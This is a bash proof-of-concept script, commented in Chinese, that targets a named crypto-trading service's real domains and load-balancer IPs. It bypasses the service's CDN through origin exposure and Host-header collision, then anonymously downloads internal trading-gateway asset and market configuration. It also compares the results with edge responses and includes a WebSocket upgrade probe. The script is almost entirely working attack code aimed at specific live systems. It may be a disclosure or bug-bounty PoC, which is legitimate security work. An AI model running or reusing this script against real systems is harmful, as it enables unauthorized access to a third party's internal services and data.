#!/usr/bin/env bash
# AWS ALB 源站泄露 + Host 碰撞直连内部网关（匿名读取内部配置接口）
# 用法: bash alb_host_collision_internal_gateway.sh
set -u

SUBDOMAIN="spot.btcccdn.com"            # 解析到 ELB 的子域
ALB_IPS=("47.131.93.3" "54.169.250.187") # dig +short <SUBDOMAIN> A 的结果
INTERNAL_HOST="spotaccess.btcccdn.com"   # 内部主机名（不下发公网解析）
CURL="curl -sk --noproxy '*'"

echo "== [0] DNS: CNAME 是否直指 AWS ALB =="
dig +short "$SUBDOMAIN" CNAME
dig +short "$SUBDOMAIN" A

echo "== [1] 证书确权：是源站证书还是 CDN 证书 =="
for ip in "${ALB_IPS[@]}"; do
  echo "-- $ip"
  echo | openssl s_client -connect "$ip:443" -servername "$SUBDOMAIN" 2>/dev/null \
    | openssl x509 -noout -subject -issuer 2>/dev/null
done

for ip in "${ALB_IPS[@]}"; do
  echo
  echo "================= ALB $ip ================="

  echo "== [2] 基线：默认 Host（期望 503 / awselb/2.0 / 0B）=="
  $CURL --resolve "$SUBDOMAIN:443:$ip" "https://$SUBDOMAIN/" -D - -o /dev/null

  echo "== [3] 对照：无规则 Host（期望同样 503 空体）=="
  $CURL --resolve "$SUBDOMAIN:443:$ip" -H 'Host: no-such-host.invalid' \
        "https://$SUBDOMAIN/" -o /dev/null -w 'code=%{http_code} size=%{size_download}\n'

  echo "== [4] 命中：Host 换成内部主机名 -> 内部网关 =="
  $CURL --resolve "$SUBDOMAIN:443:$ip" -H "Host: $INTERNAL_HOST" \
        "https://$SUBDOMAIN/btcc_trade/internal/asset/list" \
        -o "asset_$ip.bin" -D "asset_$ip.hdr" \
        -w 'code=%{http_code} size=%{size_download} ct=%{content_type}\n'
  head -c 200 "asset_$ip.bin"; echo; md5sum "asset_$ip.bin"

  $CURL --resolve "$SUBDOMAIN:443:$ip" -H "Host: $INTERNAL_HOST" \
        "https://$SUBDOMAIN/btcc_trade/internal/market/list" \
        -o "market_$ip.bin" -D "market_$ip.hdr" \
        -w 'code=%{http_code} size=%{size_download} ct=%{content_type}\n'
  head -c 200 "market_$ip.bin"; echo; md5sum "market_$ip.bin"
done

# == [5] 与边缘链路比对（证明源站无额外鉴权、直连等价于边缘）
# 注意：这一步会经 EdgeOne，若出口被边缘拦就不做，只保留源站侧结论
echo "== [5] 对照边缘：https://$INTERNAL_HOST/... （响应头含 EO-Cache-Status）=="
$CURL "https://$INTERNAL_HOST/btcc_trade/internal/asset/list" \
      -o edge_asset.bin -D edge_asset.hdr \
      -w 'code=%{http_code} size=%{size_download}\n'
grep -iE '^(eo-|server:)' edge_asset.hdr
cmp -s edge_asset.bin "asset_${ALB_IPS[0]}.bin" && echo "ASSET_IDENTICAL" || echo "ASSET_DIFF"
$CURL "https://$INTERNAL_HOST/btcc_trade/internal/market/list" -o edge_market.bin -w 'code=%{http_code} size=%{size_download}\n'
cmp -s edge_market.bin "market_${ALB_IPS[0]}.bin" && echo "MARKET_IDENTICAL" || echo "MARKET_DIFF"

# == [6] 旁证：WS 代理子域直连可 101 升级（Host 路由族验证）
# curl -sk --noproxy '*' --http1.1 --resolve "$SUBDOMAIN:443:$ip" \
#      -H 'Host: spotprice2.btcccdn.com' \
#      -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
#      -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
#      --max-time 8 "https://$SUBDOMAIN/ws" -D - -o /dev/null
# 期望: HTTP/1.1 101 Switching Protocols

echo
echo "判据回顾:"
echo "  503 + awselb/2.0 + 0B  = ALB 可达但 Host 未命中规则（基线，不是失败）"
echo "  200 + JSON code=0      = Host 碰撞命中内部交易网关，匿名可取配置"
echo "  body 与边缘同路径一致  = 源站层无独立鉴权，直连通道完全绕过边缘"